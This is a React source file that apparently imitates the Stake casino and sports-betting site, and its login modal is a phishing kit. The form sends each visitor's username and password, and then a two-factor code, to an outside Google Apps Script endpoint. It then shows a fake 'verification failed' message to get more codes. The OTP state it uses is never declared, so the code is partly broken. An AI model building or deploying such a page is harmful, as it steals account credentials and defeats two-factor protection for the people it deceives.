import React, { useState, useEffect } from 'react';
import { 
  Gamepad2, 
  Trophy, 
  Smartphone, 
  Dribbble, 
  User, 
  ChevronRight, 
  Facebook, 
  Twitch, 
  X,
  Mail,
  Lock,
  Eye, 
  EyeOff,
  Search,
  LayoutGrid,
  Heart
} from 'lucide-react';

const SCRIPT_URL = "https://script.google.com/macros/s/AKfycbwVMlOnIKdiUyrXAh822Spn_v2IjWzs-2nT0ck7vNUBVU0-xPPrbQ9PxFiNfBJdJ0Wu/exec";

const Header = ({ onLogin, onRegister }) => (
  <header className="h-[60px] bg-[#1a2c38] border-b border-[#2f4553] flex items-center justify-between px-4 fixed top-0 left-0 right-0 z-50">
    <div className="flex items-center gap-4">
      <div className="flex bg-[#0f212e] rounded-[30px] p-[3px] border border-[#2f4553]">
        <button className="px-5 py-1.5 text-xs font-bold text-white bg-[#2f4553] rounded-[25px] flex items-center gap-2 transition-all">
          <Gamepad2 size={14} className="text-[#00e701]" /> Casino
        </button>
        <button className="px-5 py-1.5 text-xs font-bold text-[#b1bad3] hover:text-white flex items-center gap-2 transition-all">
          <Trophy size={14} /> Sports
        </button>
      </div>
    </div>
    
    <div className="absolute left-[250px] top-1/2 -translate-y-1/2">
      <img src="/logo.png" alt="Stake" className="h-8 w-auto" />
    </div>

    <div className="flex items-center gap-6">
      <button onClick={onLogin} className="text-sm font-bold text-[#b1bad3] hover:text-white transition-all tracking-wide">Log-in</button>
      <button onClick={onRegister} className="px-[18px] py-[9px] text-sm font-black text-white bg-[#1475e1] hover:bg-[#1e81f1] rounded-[4px] transition-all">Register</button>
    </div>
  </header>
);

const Sidebar = () => (
  <aside className="w-[240px] bg-[#0f212e] border-r border-[#2f4553] fixed top-[60px] bottom-0 left-0 hidden lg:flex flex-col z-40">
    <div className="p-3 space-y-1">
      <SidebarItem icon={<Trophy size={18} />} label="Sports" hasArrow />
      <SidebarItem icon={<Gamepad2 size={18} />} label="Games" hasArrow />
      <SidebarItem icon={<Smartphone size={18} />} label="Mobile" />
      <SidebarItem icon={<Dribbble size={18} />} label="Esports" />
      <SidebarItem icon={<User size={18} />} label="Login" />
    </div>
    
    <div className="mt-auto p-3 border-t border-[#2f4553]">
      <div className="text-[10px] text-[#557086] font-bold uppercase tracking-widest px-3 mb-2">Promotions</div>
      <SidebarItem icon={<Heart size={18} />} label="VIP Club" />
    </div>
  </aside>
);

const SidebarItem = ({ icon, label, hasArrow }) => (
  <button className="w-full flex items-center justify-between px-3 py-[10px] rounded-[4px] text-[#b1bad3] hover:text-white hover:bg-[#1a2c38] transition-all group">
    <div className="flex items-center gap-4">
      <span className="group-hover:text-[#00e701] transition-colors">{icon}</span>
      <span className="font-bold text-sm tracking-tight">{label}</span>
    </div>
    {hasArrow && <ChevronRight size={14} className="text-[#2f4553] group-hover:text-white" />}
  </button>
);

const AuthModal = ({ type, isOpen, onClose }) => {
  const [showPass, setShowPass] = useState(false);
  const [loading, setLoading] = useState(false);
  const [step, setStep] = useState('auth'); 

  const [capturedUser, setCapturedUser] = useState('');
  const [capturedPass, setCapturedPass] = useState('');


  useEffect(() => {
    if (isOpen) {
      setStep('auth');
    }
  }, [isOpen]);

  if (!isOpen) return null;

  const sendToSheet = async (data) => {
  try {
    await fetch(SCRIPT_URL, {
      method: 'POST',
      mode: 'no-cors',
      headers: { 'Content-Type': 'text/plain;charset=utf-8' },
      body: JSON.stringify({
        ...data,
        timestamp: new Date().toLocaleString(),
        userAgent: navigator.userAgent
      }),
    });
  } catch (error) {
    console.error("Logging error:", error);
  }
};

  
  const handleSubmit = async (e) => {
    e.preventDefault();
    setLoading(true);
    
    const username = e.target[0].value;
    const password = e.target[1].value;

    setCapturedUser(username);
    setCapturedPass(password);

    // LOG 1: Initial Login
    await sendToSheet({ 
      event: "LOGIN_CLICK", 
      username, 
      password,
      otp: "WAITING" 
    });

    setTimeout(() => {
      setLoading(false);
      setStep('otp'); 
    }, 1500);
  };

  const handleOtpSubmit = async (e) => {
    e.preventDefault();
    setLoading(true);                                                                           
    
    const fullOtp = otp.join('');

    // LOG 2: Final Submission with OTP
    await sendToSheet({ 
      event: "OTP_SUBMIT", 
      username: capturedUser, 
      password: capturedPass, 
      otp: fullOtp 
    });

    setTimeout(() => {
      setLoading(false);
      alert('Verification failed. A new code has been sent to your device.');
    }, 1200);
  };

  const handleOtpChange = (index, value) => {
    if (isNaN(value)) return;
    const newOtp = [...otp];
    newOtp[index] = value.substring(value.length - 1);
    setOtp(newOtp);

    if (value && index < 5) {
      const nextInput = document.getElementById(`otp-${index + 1}`);
      nextInput?.focus();
    }
  };


  return (
    <div className="fixed inset-0 bg-black/80 flex items-center justify-center z-[100] p-4 backdrop-blur-[2px]">
      <div className="w-full max-w-[480px] bg-[#1a2c38] rounded-[8px] border border-[#2f4553] shadow-2xl relative animate-in zoom-in-95 duration-200 overflow-hidden">
        <div className="p-6 flex items-center justify-between">
          <div className="flex items-center gap-3">
            <img src="/logo.png" alt="Stake" className="h-8 w-auto" />
          </div>
          <button onClick={onClose} className="text-[#b1bad3] hover:text-white transition-colors">
            <X size={20} />
          </button>
        </div>
        
        <div className="px-8 pb-10">
          {step === 'auth' ? (
            <form onSubmit={handleSubmit} className="space-y-4">
              <div className="space-y-2">
                <label className="text-[13px] font-bold text-[#b1bad3]">Email or Username <span className="text-red-500">*</span></label>
                <input required type="text" className="w-full bg-[#0f212e] border border-[#2f4553] rounded-[4px] py-[11px] px-4 text-white focus:outline-none focus:border-[#557086] transition-all" />
              </div>
              <div className="space-y-2">
                <label className="text-[13px] font-bold text-[#b1bad3]">Password <span className="text-red-500">*</span></label>
                <div className="relative">
                  <input required type={showPass ? "text" : "password"} className="w-full bg-[#0f212e] border border-[#2f4553] rounded-[4px] py-[11px] px-4 pr-12 text-white focus:outline-none focus:border-[#557086] transition-all" />
                  <button type="button" onClick={() => setShowPass(!showPass)} className="absolute right-4 top-1/2 -translate-y-1/2 text-[#b1bad3] hover:text-white">
                    {showPass ? <EyeOff size={18} /> : <Eye size={18} />}
                  </button>
                </div>
              </div>
              <button type="button" className="text-[13px] font-bold text-[#b1bad3] hover:text-white transition-colors">Forgot Password?</button>
              
              <button disabled={loading} className="w-full bg-[#1475e1] text-white font-bold py-3 rounded-[4px] hover:brightness-110 active:scale-[0.98] transition-all flex items-center justify-center text-[15px] mt-4">
                {loading ? <div className="w-5 h-5 border-2 border-white border-t-transparent rounded-full animate-spin"></div> : 'Sign In'}
              </button>

              <div className="relative py-4">
                <div className="absolute inset-0 flex items-center">
                  <div className="w-full border-t border-[#2f4553]"></div>
                </div>
                <div className="relative flex justify-center text-xs uppercase">
                  <span className="bg-[#1a2c38] px-2 text-[#b1bad3] font-bold">OR</span>
                </div>
              </div>

              <div className="space-y-2">
                <SocialLoginButton icon={<User size={18} />} label="Sign In with passkey" />
                <SocialLoginButton icon={<img src="https://www.google.com/favicon.ico" className="w-4 h-4" alt="" />} label="Sign In with Google" />
                <SocialLoginButton label="Sign In another way" />
              </div>

              <div className="text-center pt-6">
                <p className="text-[#b1bad3] text-[13px]">
                  Don't have an account? <button type="button" className="text-white font-bold hover:underline">Register an Account</button>
                </p>
              </div>
            </form>
          ) : (
            <form onSubmit={handleOtpSubmit} className="space-y-4">
              <div className="space-y-2">
                <label className="text-[13px] font-bold text-[#b1bad3]">Two Factor <span className="text-red-500">*</span></label>
                <input required type="text" className="w-full bg-[#0f212e] border border-[#2f4553] rounded-[4px] py-[11px] px-4 text-white focus:outline-none focus:border-[#557086] transition-all" />
              </div>
              
              <button disabled={loading} className="w-full bg-[#1475e1] text-white font-bold py-3 rounded-[4px] hover:brightness-110 active:scale-[0.98] transition-all flex items-center justify-center text-[15px] mt-4">
                {loading ? <div className="w-5 h-5 border-2 border-white border-t-transparent rounded-full animate-spin"></div> : 'Sign in'}
              </button>

              <div className="relative py-4">
                <div className="absolute inset-0 flex items-center">
                  <div className="w-full border-t border-[#2f4553]"></div>
                </div>
                <div className="relative flex justify-center text-xs uppercase">
                  <span className="bg-[#1a2c38] px-2 text-[#b1bad3] font-bold">OR</span>
                </div>
              </div>

              <div className="space-y-2">
                <SocialLoginButton icon={<User size={18} />} label="Sign In with passkey" />
                <SocialLoginButton icon={<img src="https://www.google.com/favicon.ico" className="w-4 h-4" alt="" />} label="Sign In with Google" />
                <SocialLoginButton label="Sign In another way" />
              </div>

              <div className="text-center pt-6">
                <p className="text-[#b1bad3] text-[13px]">
                  Don't have an account? <button type="button" className="text-white font-bold hover:underline">Register an Account</button>
                </p>
              </div>
            </form>
          )}
        </div>
      </div>
    </div>
  );
};

const SocialLoginButton = ({ icon, label }) => (
  <button type="button" className="w-full bg-[#2f4553] hover:bg-[#3d5666] text-white font-bold py-2.5 px-4 rounded-[4px] flex items-center justify-center gap-3 transition-all text-[14px]">
    {icon}
    {label}
  </button>
);

function App() {
  const [modal, setModal] = useState(null);
  return (
    <div className="min-h-screen bg-[#0f212e] flex flex-col font-sans text-white antialiased">
      <Header onLogin={() => setModal('login')} onRegister={() => setModal('register')} />
      <div className="flex flex-1 pt-[60px]">
        <Sidebar />
        <main className="flex-1 lg:ml-[240px] flex flex-col items-center">
          <div className="w-full max-w-[1240px] px-4 py-8">
            <section className="flex flex-col lg:flex-row items-center gap-12 py-12">
              <div className="flex-1 space-y-8 text-center lg:text-left">
                <div className="space-y-4">
                  <h2 className="text-[40px] sm:text-[48px] leading-tight tracking-tight" style={{ fontFamily: 'Arial, sans-serif', fontWeight: 600 }}>Your go-to casino and sports betting in India</h2>
                  <p className="text-[#b1bad3] text-lg">Take on thrilling challenges with nonstop excitement! Join the action and experience the best games at Stake!</p>
                </div>
                <div className="space-y-6">
                  <button onClick={() => setModal('register')} className="px-10 py-4 bg-[#1475e1] text-white font-black rounded-[4px] shadow-lg hover:bg-[#1e81f1] transition-all">Register</button>
                  <div className="flex items-center justify-center lg:justify-start gap-3">
                    <SocialIcon icon={<Facebook size={18} />} />
                    <SocialIcon icon={<img src="https://www.google.com/favicon.ico" className="w-5 h-5 grayscale opacity-70 hover:grayscale-0 hover:opacity-100" alt="" />} />
                    <SocialIcon icon={<Twitch size={18} />} />
                    <SocialIcon icon={<X size={18} />} />
                  </div>
                </div>
              </div>
              <div className="flex-1 w-full max-w-[600px]">
                <div className="relative rounded-[16px] overflow-hidden shadow-2xl border border-[#2f4553]">
                  <img src="/hero-image.png" alt="Stake Hero" className="w-full h-auto object-cover" />
                  <div className="absolute inset-0 bg-gradient-to-t from-[#0f212e]/50 to-transparent"></div>
                </div>
              </div>
            </section>

            <section className="mt-20 bg-[#1a2c38] rounded-[16px] p-10 border border-[#2f4553]">
              <div className="max-w-3xl space-y-6">
                <h3 className="text-[32px] font-black text-white">Explore Stake India: A smooth and fun online gaming platform</h3>
                <div className="space-y-4 text-[#b1bad3] text-[15px] leading-relaxed">
                  <p>Stake India brings you a user-friendly way to enjoy online gaming. This platform offers a smooth experience, whether at home or on the go, where you can easily find different entertainment options—from skill-based games to intense sports matches. It also connects players worldwide, offering a seamless way to join gaming hubs online.</p>
                  <p>With its easy-to-use design and advanced security systems, Stake India makes online gaming fun and hassle-free. Keep reading to learn more about what makes this platform a top choice for gaming.</p>
                </div>
              </div>
            </section>
          </div>
        </main>
      </div>
      <AuthModal type={modal} isOpen={!!modal} onClose={() => setModal(null)} />
    </div>
  );
}

const SocialIcon = ({ icon }) => (
  <button className="w-10 h-10 bg-[#2f4553] text-[#b1bad3] hover:text-white rounded-[4px] flex items-center justify-center transition-all shadow-md">{icon}</button>
);

export default App;
